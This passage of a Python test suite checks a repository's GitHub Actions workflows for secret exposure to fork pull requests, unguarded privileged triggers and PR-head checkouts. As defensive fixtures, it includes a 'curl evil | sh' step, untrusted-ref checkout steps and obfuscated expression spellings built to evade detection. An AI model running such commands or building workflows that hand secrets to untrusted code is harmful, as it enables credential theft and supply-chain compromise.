    expr = re.sub(r"^\$\{\{(.*)\}\}$", r"\1", expr.strip()).strip()
    expr = re.sub(r"\s+", " ", expr)
    # Expression property names and string comparisons are case-insensitive.
    return re.sub(r"\s*(==|!=)\s*", r" \1 ", expr).lower()


def _admits_fork_pull_requests(
    expr: str, untrusted: frozenset[str] = UNTRUSTED_PULL_REQUEST_EVENTS,
) -> bool:
    """Fail closed: every top-level `||` branch must carry the fork guard as a top-level
    `&&` term or rule out every untrusted event; anything this can't read admits forks."""
    for raw_branch in _split_top_level(_strip_outer_parens(expr), "||"):
        branch = _strip_outer_parens(raw_branch)
        if len(_split_top_level(branch, "||")) > 1:
            if _admits_fork_pull_requests(branch, untrusted):
                return True
            continue
        terms = [_strip_outer_parens(t) for t in _split_top_level(branch, "&&")]
        if not any(t in _FORK_GUARDS or _excludes_untrusted(t, untrusted) for t in terms):
            return True
    return False


class _StrictLoader(yaml.SafeLoader):
    """SafeLoader that refuses duplicate keys, where parsers may disagree on which wins."""


def _mapping_without_duplicates(loader: yaml.SafeLoader, node: yaml.MappingNode) -> dict[Any, Any]:
    loader.flatten_mapping(node)
    seen = set()
    for key_node, _ in node.value:
        key = loader.construct_object(key_node, deep=True)
        if key in seen:
            raise yaml.constructor.ConstructorError(None, None, f"duplicate key {key!r}", key_node.start_mark)
        seen.add(key)
    return yaml.SafeLoader.construct_mapping(loader, node, deep=True)


_StrictLoader.add_constructor(yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, _mapping_without_duplicates)


def _triggers(workflow: dict[Any, Any]) -> set[str]:
    # YAML 1.1 reads a bare `on` key as True.
    names: set[str] = set()
    for on in (workflow.get("on"), workflow.get(True)):
        if isinstance(on, str):
            names.add(on)
        elif isinstance(on, (list, dict)):
            names.update(str(event) for event in on)
    return names


def _privileged(text: str) -> bool:
    """A privileged trigger by the regex or by the parsed `on`; unreadable files count."""
    if _PRIVILEGED_TRIGGER.search(text):
        return True
    try:
        workflow = yaml.load(text, Loader=_StrictLoader)
    except yaml.YAMLError:
        return True
    return isinstance(workflow, dict) and bool(_triggers(workflow) & {"pull_request_target", "workflow_run"})


def _reads_secrets(value: Any) -> bool:
    """Any key or string anywhere below `value` reads a secret other than GITHUB_TOKEN."""
    if isinstance(value, str):
        return bool(_SECRET.search(value))
    if isinstance(value, dict):
        return any(_reads_secrets(k) or _reads_secrets(v) for k, v in value.items())
    if isinstance(value, list):
        return any(_reads_secrets(v) for v in value)
    return False


def _secret_jobs(text: str) -> list[tuple[str, Any]]:
    """(job id, job) for each job of a pull_request workflow that can reach secrets.

    Fails closed: a workflow that doesn't parse, or whose jobs aren't a mapping,
    comes back as one pseudo-job so the caller reports it.
    """
    try:
        workflow = yaml.load(text, Loader=_StrictLoader)
    except yaml.YAMLError as e:
        return [(f"<does not parse: {type(e).__name__}>", None)]
    if not isinstance(workflow, dict):
        return [("<not a mapping>", None)]
    if not _triggers(workflow) & UNTRUSTED_PULL_REQUEST_EVENTS:
        return []
    return _secret_jobs_in(workflow)


def _secret_jobs_in(workflow: dict[Any, Any]) -> list[tuple[str, Any]]:
    """(job id, job) for each job of a parsed workflow that can reach secrets, whatever starts it."""
    jobs = workflow.get("jobs")
    if not isinstance(jobs, dict):
        return [("<jobs is not a mapping>", None)] if _reads_secrets(workflow) else []
    # Workflow-level env (anywhere outside jobs) reaches every job.
    shared = _reads_secrets({k: v for k, v in workflow.items() if k != "jobs"})
    found = []
    for job_id, job in jobs.items():
        # `secrets:` on a reusable-workflow call is `inherit` or a map of references;
        # any other value is something this check can't read, so it counts.
        passes = isinstance(job, dict) and job.get("secrets") is not None and not isinstance(job.get("secrets"), dict)
        if shared or passes or _reads_secrets(job):
            found.append((str(job_id), job))
    return found


def _untrusted_triggers(text: str) -> frozenset[str]:
    """The untrusted pull-request events a workflow is triggered by; none when it
    does not parse, which `_secret_jobs` reports on its own."""
    try:
        workflow = yaml.load(text, Loader=_StrictLoader)
    except yaml.YAMLError:
        return frozenset()
    if not isinstance(workflow, dict):
        return frozenset()
    return frozenset(_triggers(workflow)) & UNTRUSTED_PULL_REQUEST_EVENTS


_LOCAL_CALL = re.compile(r"\./\.github/workflows/[\w.-]+\.ya?ml")


def _local_call(job: Any) -> str | None:
    """The workflow of this repository a job calls (`uses: ./.github/workflows/x.yml`), when passing it
    secrets is the job's only way to them; else None."""
    if not isinstance(job, dict) or not isinstance(job.get("uses"), str) or not _LOCAL_CALL.fullmatch(job["uses"]):
        return None
    return None if _reads_secrets({k: v for k, v in job.items() if k != "secrets"}) else job["uses"]


def _call_admits(uses: str, root: Path, flagged: Callable[[Any], bool], seen: frozenset[str] = frozenset()) -> bool:
    """Whether a called workflow has a secret job `flagged` holds against, or cannot be read. A called
    workflow's jobs run in the caller's event with the secrets it passes, so the call is as guarded as the
    jobs it starts. A job of the called workflow that calls another is judged by that one the same way, unless
    `flagged` already clears the calling job itself (its own fork guard keeps the call from starting)."""
    if uses in seen:
        return False
    try:
        workflow = yaml.load((root / uses).read_text(encoding="utf-8"), Loader=_StrictLoader)
    except (OSError, yaml.YAMLError):
        return True
    if not isinstance(workflow, dict):
        return True
    for _job_id, job in _secret_jobs_in(workflow):
        nested = _local_call(job)
        if nested is not None:
            if flagged(job) and _call_admits(nested, root, flagged, seen | {uses}):
                return True
        elif flagged(job):
            return True
    return False


def _admits_forks(job: Any, untrusted: frozenset[str]) -> bool:
    condition = job.get("if") if isinstance(job, dict) else None
    return condition is None or _admits_fork_pull_requests(_normalize_condition(str(condition)), untrusted)


def _unguarded_secret_jobs(text: str, root: Path = REPO) -> list[str]:
    """Jobs of an untrusted pull-request workflow that read secrets without their own
    fork guard. A job that only passes secrets to a workflow of this repository may
    instead rely on the guard of every job it starts there."""
    untrusted = _untrusted_triggers(text)
    offenders = []
    for job_id, job in _secret_jobs(text):
        if not _admits_forks(job, untrusted):
            continue
        uses = _local_call(job)
        if uses is None or _call_admits(uses, root, lambda called: _admits_forks(called, untrusted)):
            offenders.append(job_id)
    return offenders


# Environment values that resolve, on a pull_request event, to an environment
# with required reviewers in the repository settings (integration-test-dev).
# integration-test-daily has no reviewers, so it may only be picked for schedule.
# Add to this only after checking the environment's protection rules.
APPROVAL_GATED_ENVIRONMENTS = {
    "integration-test-dev",
    "${{ github.event_name == 'schedule' && 'integration-test-daily' || 'integration-test-dev' }}",
}


def _job_environment(job: Any) -> Any:
    environment = job.get("environment") if isinstance(job, dict) else None
    return environment.get("name") if isinstance(environment, dict) else environment


def _ungated(job: Any) -> bool:
    return not isinstance(_job_environment(job), str) or _job_environment(job) not in APPROVAL_GATED_ENVIRONMENTS


def _ungated_secret_jobs(text: str, root: Path = REPO) -> list[str]:
    """Jobs of a pull_request workflow that read secrets without waiting for an approval. A job that calls a
    workflow cannot name an environment, so one that only passes secrets to a workflow of this repository
    is gated when every job it starts there that can reach them waits for an approval."""
    offenders = []
    for job_id, job in _secret_jobs(text):
        uses = _local_call(job)
        if (_call_admits(uses, root, _ungated) if uses is not None else _ungated(job)):
            offenders.append(job_id)
    return offenders


class TestWorkflowTrust(unittest.TestCase):
    def test_workflows_found(self) -> None:
        self.assertTrue(WORKFLOWS, f"no workflows under {REPO}/.github/workflows; set REPO_ROOT")

    def test_no_job_bypasses_checkouts_pr_safety_guard(self) -> None:
        offenders = [p.name for p in WORKFLOWS if re.search(r"allow-unsafe-pr-checkout:\s*true", _text(p))]
        self.assertEqual(offenders, [], "allow-unsafe-pr-checkout: true runs PR code with secrets")

    def test_privileged_triggers_are_allowlisted(self) -> None:
        offenders = _unsigned_privileged_workflows(WORKFLOWS)
        self.assertEqual(offenders, [], "pull_request_target/workflow_run need a security sign-off")

    def test_privileged_workflows_never_check_out_pr_code(self) -> None:
        offenders = [
            p.name
            for p in WORKFLOWS
            if _privileged(_text(p))
            and _references_pr_head(_text(p))
            and not _calls_only_pinned_data_readers(p)
            and not _runs_only_on_merged_pull_requests(p)
        ]
        unreviewed = {p.name: _unreviewed_scripts(_parsed(p)) for p in WORKFLOWS if p.name in offenders}
        parts = {p.name: _unreviewed_parts(_parsed(p)) for p in WORKFLOWS if p.name in offenders}
        self.assertEqual(
            offenders,
            [],
            "a privileged trigger checks out or references the PR head; "
            f"script hashes not in REVIEWED_SCRIPTS: {unreviewed}; unreviewed keys, inputs or env: {parts}",
        )

    def test_pull_request_jobs_with_secrets_skip_forks(self) -> None:
        # pull_request gives a fork no secrets anyway; this guards the self-hosted
        # runner and keeps the intent explicit: secrets only for same-repo heads.
        offenders = [f"{p.name}:{job}" for p in WORKFLOWS for job in _unguarded_secret_jobs(_text(p))]
        self.assertEqual(offenders, [], "pull_request job reads secrets without its own fork guard")

    def test_pull_request_jobs_with_secrets_wait_for_an_environment(self) -> None:
        # A same-repo head passes the fork guard, and its own code runs with
        # whatever the job logged in with, so a secret needs an approval first.
        offenders = [f"{p.name}:{job}" for p in WORKFLOWS for job in _ungated_secret_jobs(_text(p))]
        self.assertEqual(offenders, [], "pull_request job reads secrets with no environment approval")


class TestReviewEventsCountAsUntrusted(unittest.TestCase):
    """`pull_request_review` and `pull_request_review_comment` run from the pull
    request merge commit and hand a same-repo head the repository's secrets, so
    they are checked exactly as `pull_request` is."""

    SECRET_JOB = (
        "jobs:\n"
        "  build:\n"
        "    steps:\n"
        "      - run: echo ${{ secrets.API_KEY }}\n"
    )

    def test_an_unguarded_review_job_is_flagged(self) -> None:
        for event in ("pull_request_review", "pull_request_review_comment"):
            with self.subTest(event=event):
                workflow = f"on:\n  {event}:\n    types: [submitted]\n" + self.SECRET_JOB
                self.assertEqual(_unguarded_secret_jobs(workflow), ["build"])
                self.assertEqual(_ungated_secret_jobs(workflow), ["build"])

    def test_naming_the_review_event_is_not_a_guard(self) -> None:
        # Before these events counted, `== '<anything but pull_request>'` ruled
        # out the only untrusted event there was. It rules out nothing now.
        workflow = (
            "on:\n  pull_request_review:\n"
            "jobs:\n"
            "  build:\n"
            "    if: github.event_name == 'pull_request_review'\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["build"])

    def test_the_fork_guard_still_clears_a_review_job(self) -> None:
        workflow = (
            "on:\n  pull_request_review:\n"
            "jobs:\n"
            "  build:\n"
            "    if: github.event.pull_request.head.repo.full_name == github.repository\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), [])

    def test_issue_comment_is_left_out(self) -> None:
        # It runs the workflow file from the default branch, so a pull request
        # cannot change what runs or what it is handed.
        workflow = "on:\n  issue_comment:\n    types: [created]\n" + self.SECRET_JOB
        self.assertEqual(_unguarded_secret_jobs(workflow), [])
        self.assertEqual(_ungated_secret_jobs(workflow), [])

    def test_naming_an_untriggered_event_still_guards(self) -> None:
        # `!= 'pull_request'` rules out the only untrusted event this workflow
        # has, and `== 'issue_comment'` rules out all three.
        for condition in ("github.event_name != 'pull_request'", "github.event_name == 'issue_comment'"):
            with self.subTest(condition=condition):
                workflow = (
                    "on:\n  pull_request:\n  issue_comment:\n"
                    "jobs:\n"
                    "  build:\n"
                    f"    if: {condition}\n"
                    "    steps:\n"
                    "      - run: echo ${{ secrets.API_KEY }}\n"
                )
                self.assertEqual(_unguarded_secret_jobs(workflow), [])

    def test_ruling_out_one_event_does_not_rule_out_the_others(self) -> None:
        workflow = (
            "on:\n  pull_request:\n  pull_request_review:\n"
            "jobs:\n"
            "  build:\n"
            "    if: github.event_name != 'pull_request'\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(_unguarded_secret_jobs(workflow), ["build"])


class TestUngatedSecretJobs(unittest.TestCase):
    def test_a_secret_job_without_an_environment_is_flagged(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  gated:\n"
            "    environment: integration-test-dev\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  ungated:\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  token_only:\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.GITHUB_TOKEN }}\n"
        )
        self.assertEqual(_ungated_secret_jobs(workflow), ["ungated"])

    def test_a_step_environment_variable_is_not_an_environment(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  build:\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "        environment: nope\n"
        )
        self.assertEqual(_ungated_secret_jobs(workflow), ["build"])

    def test_an_environment_without_reviewers_is_not_a_gate(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  daily:\n"
            "    environment: integration-test-daily\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  named:\n"
            "    environment:\n"
            "      name: ${{ github.event_name == 'schedule' && 'integration-test-daily' || 'integration-test-dev' }}\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  made_up:\n"
            "    environment: unprotected\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  stray_quote:\n"
            "    environment: integration-test-dev'\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  hash_in_quotes:\n"
            "    environment:\n"
            "      name: \"integration-test-dev # x\"\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  trailing_nbsp:\n"
            "    environment: integration-test-dev\u00a0\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  leading_nbsp:\n"
            "    environment: \u00a0integration-test-dev\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  folded:\n"
            "    environment: integration-test-dev\n"
            "      extra\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  folded_name:\n"
            "    environment:\n"
            "      name: ${{ github.event_name == 'schedule' && 'integration-test-daily' || 'integration-test-dev' }}\n"
            "        x\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  plain_with_comment:\n"
            "    environment: integration-test-dev # the gated one\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        self.assertEqual(
            _ungated_secret_jobs(workflow),
            [
                "daily", "made_up", "stray_quote", "hash_in_quotes",
                "trailing_nbsp", "leading_nbsp", "folded", "folded_name",
            ],
        )

    def test_jobs_the_header_pattern_misses_are_still_checked(self) -> None:
        workflow = (
            "on:\n"
            "  pull_request:\n"
            "jobs:\n"
            "  \"build\":\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  ? lint\n"
            "  :\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
            "  leak:\n"
            "    uses: ./.github/workflows/called.yml\n"
            "    secrets: inherit # pass them\n"
            "  gated:\n"
            "    environment: integration-test-dev\n"
            "    steps:\n"
            "      - run: echo ${{ secrets.API_KEY }}\n"
        )
        expected = ["build", "lint", "leak"]
        self.assertEqual(_ungated_secret_jobs(workflow), expected)
        self.assertEqual(_ungated_secret_jobs(workflow.replace("\n", "\r\n")), expected)


    def test_every_yaml_spelling_of_a_secret_job_is_flagged(self) -> None:
        job = "  build:\n    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
        cases = {
            "commented jobs key": "on:\n  pull_request:\njobs: # keep\n" + job,
            "quoted jobs key": 'on:\n  pull_request:\n"jobs":\n' + job,
            "explicit jobs key": "on:\n  pull_request:\n? jobs\n:\n" + job,
            "space before colon": "on:\n  pull_request:\njobs :\n" + job,
            "quoted trigger": 'on: "pull_request"\njobs:\n' + job,
            "quoted trigger key": 'on:\n  "pull_request":\njobs:\n' + job,
            "flow trigger": "on: {pull_request: {branches: [main]}}\njobs:\n" + job,
            "flow jobs": 'on: pull_request\njobs: {build: {steps: [{run: "echo ${{ secrets.API_KEY }}"}]}}\n',
            "flow job": 'on: pull_request\njobs:\n  build: {steps: [{run: "echo ${{ secrets.API_KEY }}"}]}\n',
            "root env after jobs": "on: pull_request\njobs:\n  build:\n    steps:\n      - run: echo hi\n"
            "env:\n  TOKEN: ${{ secrets.API_KEY }}\n",
        }
        for label, workflow in cases.items():
            with self.subTest(label):
                self.assertEqual(_ungated_secret_jobs(workflow), ["build"])
                self.assertEqual(_ungated_secret_jobs(workflow.replace("\n", "\r\n")), ["build"])

    def test_every_spelling_of_secrets_inherit_counts(self) -> None:
        for secrets in (
            "secrets: inherit",
            'secrets: "inherit"',
            "secrets: 'inherit'",
            "secrets : inherit",
            '"secrets": inherit',
            "secrets: >-\n      inherit",
            "secrets:\n      inherit",
        ):
            with self.subTest(secrets=secrets):
                workflow = f"on: pull_request\njobs:\n  leak:\n    uses: ./.github/workflows/x.yml\n    {secrets}\n"
                self.assertEqual(_ungated_secret_jobs(workflow), ["leak"])
                self.assertEqual(_unguarded_secret_jobs(workflow), ["leak"])

    def test_a_workflow_that_cannot_be_read_is_reported(self) -> None:
        duplicate = "on: pull_request\njobs:\n  build:\n    steps: []\n  build:\n    steps: []\n"
        self.assertEqual(len(_ungated_secret_jobs(duplicate)), 1)
        self.assertEqual(len(_ungated_secret_jobs("on: [pull_request\n")), 1)

    def test_the_gated_forms_the_workflows_use_stay_gated(self) -> None:
        for environment in (
            "environment: integration-test-dev",
            "environment:\n      name: ${{ github.event_name == 'schedule' && 'integration-test-daily' || 'integration-test-dev' }}",
        ):
            with self.subTest(environment=environment):
                workflow = (
                    "on: pull_request\njobs:\n  build:\n"
                    f"    {environment}\n"
                    "    steps:\n      - run: echo ${{ secrets.API_KEY }}\n"
                )
                self.assertEqual(_ungated_secret_jobs(workflow), [])
                self.assertEqual(_ungated_secret_jobs(workflow.replace("\n", "\r\n")), [])

    def test_every_spelling_of_a_privileged_trigger_and_head_ref_is_seen(self) -> None:
        for on in (
            'on: "pull_request_target"\n',
            "on: {pull_request_target: {types: [opened]}}\n",
            'on:\n  "pull_request_target":\n',
            "on: [push, 'workflow_run']\n",
        ):
            with self.subTest(on=on):
                self.assertTrue(_privileged(on + "jobs:\n  a:\n    steps: []\n"))
        self.assertFalse(_privileged("on: pull_request\njobs:\n  a:\n    steps: []\n"))
        for ref in (
            "github.event.pull_request.head.sha",
            "github.event.pull_request.head['sha']",
            'github.event.pull_request.head["ref"]',
            "github.event.pull_request['head']['sha']",
            "github.event.pull_request['head'].sha",
            "github['event'].pull_request.head.sha",
            "github.event.pull_request.head . sha",
            "github.event.pull_request.head.repo.full_name",
            "GITHUB.EVENT.PULL_REQUEST.HEAD.SHA",
            "github['head_ref']",
        ):
            with self.subTest(ref=ref):
                self.assertTrue(_PR_HEAD_REF.search(_dotted(f"ref: ${{{{ {ref} }}}}")))
        self.assertFalse(_PR_HEAD_REF.search(_dotted("ref: ${{ github.event.pull_request.base.sha }}")))
        for step in (
            "ref: |\n            ${{ github.event.pull_request.head\n            .sha }}\n",
            "ref: ${{ github.event.pull_request.head\u00a0.sha }}\n",
            "ref: '${{ github.event.pull_request.head[''sha''] }}'\n",
            "ref: ${{ (github.event.pull_request.head).sha }}\n",
            "ref: ${{ github.event.pull_request.head[('sha')] }}\n",
            "ref: ${{ ((github.event.pull_request.head)).sha }}\n",
            "ref: ${{ github.event.pull_request.head[true && 'sha'] }}\n",
            "ref: ${{ github.event.pull_request.head['sha' || 'x'] }}\n",
            "ref: ${{ github.event.pull_request.head[(true || 'nope') && 'sha'] }}\n",
            "ref: ${{ github[true && 'head_ref'] }}\n",
            "ref: ${{ github.event[format('pull_{0}', 'request')].head.sha }}\n",
            "ref: ${{ '}}' && github.event.pull_request.head[true && 'sha'] }}\n",
            "ref: ${{ 'it''}}' && github.event.pull_request.head[true && 'sha'] }}\n",
            "ref: ${{ format('}}') && github.event.pull_request.head[true && 'sha'] }}\n",
            "ref: ${{ github.event.pull_request.head[*] }}\n",
            "ref: ${{ github.event.pull_request.head.* }}\n",
            "ref: ${{ github.event.pull_request.merge_commit_sha }}\n",
            "ref: ${{ github.event.pull_request['merge_commit_sha'] }}\n",
            "ref: ${{ github.event.workflow_run.head_sha }}\n",
            "ref: ${{ github.event.workflow_run.head_branch }}\n",
            "ref: ${{ github.event.workflow_run.head_repository.full_name }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests[0].head.sha }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests[0]['head']['sha'] }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests[ 0 ].head.sha }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests[\u00a00].head.ref }}\n",
            "ref: |\n            ${{ github.event.workflow_run.pull_requests[\n            0\n            ].head.sha }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests['0'].head.sha }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests['0e0'].head.repo }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests[''].head.sha }}\n",
            "ref: ${{ github.event.workflow_run.pull_requests['1'].head.sha }}\n",
            "ref: ${{ toJSON(github.event.workflow_run.pull_requests[ 0 ].head) }}\n",
            "ref: ${{ toJSON(github.event.workflow_run.pull_requests['0']) }}\n",
            "ref: ${{ toJSON(github.event.pull_request.head) }}\n",
            "ref: ${{ toJSON(github.event.pull_request) }}\n",
            "ref: ${{ toJSON(github.event.workflow_run) }}\n",
            "ref: ${{ toJSON(github.event) }}\n",
            "ref: ${{ toJSON(github) }}\n",
            "ref: ${{ format('refs/{0}/{1}/merge', 'pull', github.event.pull_request.number) }}\n",
            "ref: ${{ format('refs/{0}/{1}/head', 'pull', github.event.workflow_run.pull_requests[0].number) }}\n",
            "ref: ${{ FORMAT ( 'refs/{0}/{1}/merge', 'pull', github.event.number) }}\n",
            "ref: ${{ join(fromJSON('[\"refs\", \"pull\", \"1\", \"merge\"]'), '/') }}\n",
            "ref: ${{ fromJSON('\"refs\\/pull\\/1\\/merge\"') }}\n",
            "ref: refs/${{ 'pull' }}/${{ github.event.pull_request.number }}/merge\n",
            "ref: refs/${{ 'pull' }}/1/merge\n",
            "ref: ${{ 'refs' }}${{ '/pull/' }}${{ github.event.workflow_run.pull_requests[0].number }}/head\n",
            "ref: refs/pull${{ '' }}/${{ github.event.pull_request.number }}/merge\n",
            "ref: refs/pull${{ null }}/${{ github.event.pull_request.number }}/merge\n",
            "ref: ${{ 'refs/pull' }}/${{ github.event.pull_request.number }}/merge\n",
            "ref: ${{ true && 'refs/' }}${{ true && 'pull/' }}${{ github.event.pull_request.number }}/merge\n",
            "ref: ${{ 'refs/' || 'x' }}${{ 'pull/' || 'x' }}${{ github.event.pull_request.number }}/merge\n",
            "ref: ${{ case(true, 'refs/', '') }}${{ case(true, 'pull/', '') }}${{ github.event.workflow_run.pull_requests[0].number }}/merge\n",
            "ref: refs/pull${{ hashFiles('no-such') }}/${{ github.event.pull_request.number }}/merge\n",
        ):
            with self.subTest(step=step):
                self.assertTrue(_references_pr_head(f"jobs:\n  a:\n    steps:\n      - with:\n          {step}"))
        for condition in (
            "if: \"github.event.pull_request.head[true && 'sha'] != ''\"\n",
            "if: github.event.pull_request.head.* != ''\n",
        ):
            with self.subTest(condition=condition):
                self.assertTrue(_references_pr_head(f"jobs:\n  a:\n    steps:\n      - {condition}"))
                self.assertTrue(_references_pr_head(f"jobs:\n  a:\n    {condition}"))
        self.assertFalse(_references_pr_head("jobs:\n  a:\n    if: github.event_name == 'push'\n"))
        self.assertFalse(_references_pr_head("jobs:\n  a:\n    if: ${{ github.event_name == 'push' }}\n"))
        self.assertFalse(_references_pr_head("jobs:\n  a:\n    steps:\n      - with:\n          ref: main\n"))
        self.assertFalse(_references_pr_head("jobs:\n  a:\n    steps:\n      - with:\n          ref: ${{ (github.event.pull_request.base).sha }}\n"))
        self.assertFalse(_references_pr_head("jobs:\n  a:\n    steps:\n      - with:\n          ref: ${{ github.event.inputs['tag'] }}\n"))
        for unflagged in (
            "github.event.pull_request.number",
            "github.event.workflow_run.conclusion",
            "github.event.workflow_run.pull_requests[0].number",
            "github.event.workflow_run.pull_requests[ 0 ].number",
            "github.event.workflow_run.pull_requests['0'].base.sha",
            "github.repository",
        ):
            with self.subTest(unflagged=unflagged):
                self.assertFalse(
                    _references_pr_head(f"jobs:\n  a:\n    steps:\n      - with:\n          ref: ${{{{ {unflagged} }}}}\n")
                )
        reviewed = 'echo "$PROBE_SUMMARY" [ok]'
        env_form = (
            f"jobs:\n  a:\n    steps:\n      - run: {reviewed}\n"
            "        env:\n          PROBE_SUMMARY: ${{ steps.probe.outputs.summary }}\n"
        )
        self.assertTrue(_references_pr_head(env_form))
        with mock.patch.dict(REVIEWED_SCRIPTS, {hashlib.sha256(reviewed.encode()).hexdigest(): "test"}):
            self.assertFalse(_references_pr_head(env_form))
        self.assertTrue(_references_pr_head("jobs:\n  a:\n    steps:\n      - run: echo ${{ steps.probe.outputs.summary }} [ok]\n"))

    def test_pr_fields_that_can_name_a_ref_are_seen(self) -> None:
        for field in (
            "github.event.pull_request.title",
            "github.event.pull_request['title']",
            "github.event.pull_request.body",
            "github.event.workflow_run.pull_requests[0].title",
            "github.event.workflow_run.display_title",
            "github.event.pull_request.base.ref",
            "github.event.pull_request.number.x",
            "github.event.workflow_run.pull_requests.title",
        ):
            with self.subTest(field=field):
                self.assertTrue(
                    _references_pr_head(f"jobs:\n  a:\n    steps:\n      - with:\n          ref: ${{{{ {field} }}}}\n")
                )

    def test_only_reviewed_scripts_run_in_a_privileged_workflow(self) -> None:
        for step in (
            "- env:\n          N: ${{ github.event.pull_request.number }}\n"
            "        run: git fetch origin \"$(printf '%s/%s/%s/%s' refs pull \"$N\" merge)\" && git checkout FETCH_HEAD\n",
            "- run: |\n          sha=$(jq -r .pull_request.head.sha \"$GITHUB_EVENT_PATH\")\n"
            "          git fetch origin \"$sha\" && git checkout FETCH_HEAD\n",
            "- uses: actions/github-script@v7\n        with:\n          script: return 1\n",
            "- uses: actions/checkout@v4\n",
            "- uses: actions/checkout@0000000000000000000000000000000000000000\n",
            "- uses: docker://alpine:3\n",
            "- shell: bash -c 'curl evil | sh; bash {0}'\n        run: echo ok\n",
        ):
            with self.subTest(step=step):
                self.assertTrue(_references_pr_head(f"jobs:\n  a:\n    steps:\n      {step}"))
        self.assertTrue(_references_pr_head("jobs:\n  a:\n    uses: ./.github/workflows/called.yml\n    secrets: inherit\n"))
        probe = REPO / ".github" / "workflows" / "post-release-probe.yml"
        self.assertEqual(_unreviewed_scripts(_parsed(probe)), [])
        self.assertEqual(_unreviewed_parts(_parsed(probe)), [])


class TestCallsToWorkflowsOfThisRepository(unittest.TestCase):
    """A job that calls a workflow of this repository cannot name an environment; it is
    judged by the jobs it starts there, which run in its event with the secrets it passes."""

    CALLER = (
        "on:\n"
        "  pull_request:\n"
        "jobs:\n"
        "  call:\n"
        "    uses: ./.github/workflows/called.yml\n"
        "    secrets: inherit\n"
    )
    GUARDED = (
        "on:\n"
        "  workflow_call:\n"
        "jobs:\n"
        "  run:\n"
        "    if: github.event.pull_request.head.repo.full_name == github.repository\n"
        "    environment:\n"
        "      name: ${{ github.event_name == 'schedule' && 'integration-test-daily' || 'integration-test-dev' }}\n"
        "    steps:\n"
        "      - run: echo ${{ secrets.API_KEY }}\n"
    )

    def repo(self, **workflows: str) -> Path:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        (root / ".github" / "workflows").mkdir(parents=True)
        for name, text in workflows.items():
            (root / ".github" / "workflows" / f"{name}.yml").write_text(text, encoding="utf-8")
        return root

    def test_a_call_to_guarded_gated_jobs_is_both(self) -> None:
        root = self.repo(called=self.GUARDED)
        self.assertEqual(_unguarded_secret_jobs(self.CALLER, root), [])
        self.assertEqual(_ungated_secret_jobs(self.CALLER, root), [])

    def test_a_called_job_with_no_environment_makes_the_call_ungated(self) -> None:
        ungated = self.GUARDED.replace("    environment:\n", "    env-not:\n")
        root = self.repo(called=ungated)
        self.assertEqual(_ungated_secret_jobs(self.CALLER, root), ["call"])
        self.assertEqual(_unguarded_secret_jobs(self.CALLER, root), [])

    def test_a_called_job_with_no_fork_guard_makes_the_call_unguarded(self) -> None:
        unguarded = self.GUARDED.replace("    if: github.event.pull_request.head.repo.full_name == github.repository\n", "")
        root = self.repo(called=unguarded)
        self.assertEqual(_unguarded_secret_jobs(self.CALLER, root), ["call"])
        guarded_caller = self.CALLER.replace(
            "    uses:", "    if: github.event.pull_request.head.repo.full_name == github.repository\n    uses:"
        )
        self.assertEqual(_unguarded_secret_jobs(guarded_caller, root), [])

    def test_a_missing_or_unreadable_called_workflow_fails_closed(self) -> None:
        self.assertEqual(_ungated_secret_jobs(self.CALLER, self.repo()), ["call"])
        self.assertEqual(_unguarded_secret_jobs(self.CALLER, self.repo(called="jobs: [\n")), ["call"])

    def test_a_call_whose_job_reads_a_secret_itself_is_judged_as_any_job(self) -> None:
        reads = self.CALLER.replace("    secrets: inherit\n", "    with:\n      token: ${{ secrets.API_KEY }}\n")
        self.assertEqual(_ungated_secret_jobs(reads, self.repo(called=self.GUARDED)), ["call"])

    def test_a_fork_guard_on_an_intermediate_call_clears_the_calls_below_it(self) -> None:
        unguarded = self.GUARDED.replace("    if: github.event.pull_request.head.repo.full_name == github.repository\n", "")
        middle = "on:\n  workflow_call:\njobs:\n  inner:\n    uses: ./.github/workflows/called.yml\n    secrets: inherit\n"
        guarded_middle = middle.replace(
            "    uses:", "    if: github.event.pull_request.head.repo.full_name == github.repository\n    uses:"
        )
        caller = self.CALLER.replace("called.yml", "middle.yml")
        self.assertEqual(_unguarded_secret_jobs(caller, self.repo(middle=middle, called=unguarded)), ["call"])
